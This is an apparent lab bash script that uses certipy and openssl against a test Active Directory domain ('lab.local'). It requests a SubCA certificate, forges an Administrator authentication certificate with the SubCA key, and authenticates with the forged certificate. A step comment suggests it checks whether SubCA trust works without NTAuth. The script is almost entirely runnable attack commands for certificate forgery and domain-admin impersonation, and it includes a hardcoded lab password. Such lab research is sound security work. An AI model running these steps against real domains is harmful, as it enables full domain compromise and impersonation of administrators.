#!/usr/bin/env bash
set -u
export PATH=$HOME/.local/bin:$PATH
W=/tmp/esc5b; mkdir -p $W; cd $W || exit 1
DC=10.0.0.10
CA=10.0.0.11
ts() { date '+%H:%M:%S'; }
say() { printf '\n[%s] ==== %s ====\n' "$(ts)" "$*"; }

say "1. request a SubCA certificate (published by carol) as the domain admin"
certipy req -u administrator@lab.local -p 'P@ssw0rd' -dc-ip $DC -ns $DC -target $CA \
  -ca LAB-CA01-CA -template SubCA -out subca.pfx 2>&1 | tail -6

say "2. inspect the SubCA certificate"
openssl pkcs12 -in subca.pfx -passin pass: -clcerts -nokeys -out subca.crt 2>/dev/null
openssl x509 -in subca.crt -noout -subject -issuer -dates
openssl x509 -in subca.crt -noout -text | grep -E "Basic Constraints|CA:|Key Usage|Certificate Sign|Extended Key" -A1 | head -12

say "3. forge an Administrator leaf with the SubCA key (nothing added to NTAuth)"
certipy forge -ca-pfx subca.pfx \
  -upn 'administrator@lab.local' -sid 'S-1-5-21-1111111111-2222222222-3333333333-500' \
  -subject 'CN=Administrator,CN=Users,DC=lab,DC=local' \
  -application-policies '1.3.6.1.4.1.311.20.2.2' '1.3.6.1.5.5.7.3.2' \
  -crl 'ldap:///' -out subca-admin.pfx 2>&1 | tail -3

say "4. authenticate (Q9: SubCA trust without NTAuth)"
certipy auth -pfx subca-admin.pfx -dc-ip $DC -ns $DC 2>&1 | tail -10

say "done"
